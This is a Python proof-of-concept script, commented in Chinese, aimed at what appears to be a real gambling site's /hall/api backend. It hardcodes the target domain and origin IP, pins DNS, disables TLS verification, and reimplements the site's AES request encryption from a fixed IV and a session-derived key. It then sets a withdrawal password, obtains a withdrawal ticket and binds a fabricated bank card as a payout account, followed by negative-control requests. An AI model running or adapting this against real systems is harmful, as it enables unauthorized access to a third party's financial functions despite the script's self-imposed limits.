#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
siteCode 3723 /hall/api chipher 通道：自助建立提现收款账户（certify/bindcard）最小复现
前置：自注册的正式（account_type=2，非游客）会员会话
红线：只用自己的测试账号；卡号/姓名/银行全部自造；不提交提现、不做任何真实资金动作；每发间隔 >=4.6s
依赖：requests + pycryptodome
"""
import base64, hashlib, json, socket as _sk, time, uuid
import requests
from Crypto.Cipher import AES

IV = b"5421698523412578"
API_HOST = "vip0115sdghsogs.ivbusxzn039.live"   # 同后端网关；主站前端域名的 /hall/api 是 SPA 404/310B
ORIGIN_IP = "153.43.176.78"                     # 源站（DNS 钉住，SNI/Host 不变）
SITE_CODE = "3723"
DOMAIN = "xn--039vip--4n4kl57dbu5dv2vd.jxygsc.com:7988"

TOKEN = "<SESSION_KEY>"        # 非游客会话 session_key（脱敏）
USERNAME = "<USERNAME>"        # 该会话对应账号（脱敏）
DEVICE = "<DEVICE_UUID>"

GAP = 4.6
_last = [0.0]

_sock_getaddrinfo = _sk.getaddrinfo


def _pinned_getaddrinfo(host, port, *a, **k):
    if isinstance(host, str) and host == API_HOST:
        host = ORIGIN_IP
    return _sock_getaddrinfo(host, port, *a, **k)


_sk.getaddrinfo = _pinned_getaddrinfo
import urllib3
urllib3.disable_warnings()

S = requests.Session()
S.trust_env = False
S.verify = False


def pace():
    wait = GAP - (time.time() - _last[0])
    if wait > 0:
        time.sleep(wait)
    _last[0] = time.time()


def key_k2(token, username):
    """非游客态 k2：md5(session_key + str(username))[:16]"""
    return hashlib.md5((token + str(username)).encode()).hexdigest()[:16].encode()


def enc(obj, key):
    data = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode()
    pad = 16 - len(data) % 16
    data += bytes([pad]) * pad
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(data)).decode()


def dec(text, key):
    try:
        s = "".join(str(text).split())
        raw = base64.b64decode(s + "=" * (-len(s) % 4))
        pt = AES.new(key, AES.MODE_CBC, IV).decrypt(raw)
        return pt[:-pt[-1]].decode("utf-8", "replace")
    except Exception as exc:
        return "<<dec fail %r>>" % (exc,)


def headers():
    return {
        "x-request-id": str(uuid.uuid4()),
        "webauthnDomain": DOMAIN,
        "browserfingerid": "",
        "device": DEVICE,
        "physicalDeviceModel": "unknown",
        "platformType": "5",
        "Accept": "application/json, text/plain, */*",
        "token": TOKEN,
        "username": USERNAME,
        "domain": DOMAIN,
        "x-version": "7.6.49",
        "browserType": "Chrome",
        "Referer": "https://%s/" % DOMAIN,
        "accept-language": "zh",
        "currency": "CNY",
        "operatingSystem": "Windows",
        "deviceModel": "Windows",
        "x-custom-referer": "https://%s/" % DOMAIN,
        "language": "zh",
        "appSystem": "10",
        "appVersion": "v7.6.49",
        "siteCode": SITE_CODE,
        "deviceBrand": "Chrome",
        "clienttimezone": "Asia/Shanghai",
        "x-device": "0-1",
        "Content-Type": "text/plain",
        "x-data-mode": "chipher",
    }


def call(tag, path, obj):
    pace()
    k = key_k2(TOKEN, USERNAME)
    r = S.post("https://%s%s" % (API_HOST, path), headers=headers(), data=enc(obj, k).encode(), timeout=30)
    body = r.text
    plain = dec(body, k)
    print("[%s] %s status=%s len=%s" % (tag, path, r.status_code, len(r.content)))
    print("    sent:", json.dumps(obj, ensure_ascii=False))
    print("    recv:", plain[:1200])
    return r.status_code, plain


if __name__ == "__main__":
    # P0 阳性质控：证明 k2 与会话身份成立
    call("P0_user_info", "/hall/api/member/user/info", {})

    # 1) 自助设置提现密码（真字段名 withdrawPass，必须 6 位数字）
    call("S1_modify_withdraw_pass",
         "/hall/api/member/user/security/modifyWithdrawPass",
         {"withdrawPass": "246813"})

    # 2) 用自造密码换提现票据（真字段名 withdrawalPassword）
    _, plain = call("S2_verify_withdraw_pass",
                    "/hall/api/finance/certify/verifyWithdrawalPasswordV2",
                    {"withdrawalPassword": "246813"})
    try:
        uuid_key = json.loads(plain)["data"]["key"]
    except Exception:
        raise SystemExit("未取得 data.key，停止（不要继续盲试）")

    # 3) 建提现收款账户：卡号/姓名全部自造，真实落库
    call("S3_bindcard",
         "/hall/api/finance/certify/bindcard",
         {"withdrawalUUID": uuid_key, "accountType": 1, "bank": "ICBC",
          "number": "6222021000000000777", "name": "Artex",
          "currencyCode": "CNY", "withdrawPassword": "246813"})

    # 4) 回读确认 accounts 列表条数 +1
    call("S4_withdraw_info_v2", "/hall/api/finance/certify/withdrawInfoV2", {})

    # 阴性对照：伪造票据 -> 期望 80B 41050「提现密码验证失败」
    call("N1_forged_uuid",
         "/hall/api/finance/certify/bindcard",
         {"withdrawalUUID": "00000000-0000-4000-8000-000000000000",
          "accountType": 1, "bank": "ICBC", "number": "6222021000000000779",
          "name": "Artex", "currencyCode": "CNY", "withdrawPassword": "246813"})

    # 阴性对照：旧式绑卡口径在 3723 不可用（期望 72B 4105401 系统错误）
    call("N2_legacy_bind_withdraw_account",
         "/hall/api/finance/certify/bindWithdrawAccount",
         {"withdrawalUUID": uuid_key, "accountType": 1,
          "account": "6222021000000000778", "realName": "Artex",
          "bankCode": "ICBC", "bankBranch": "工商银行", "paymentQrCode": ""})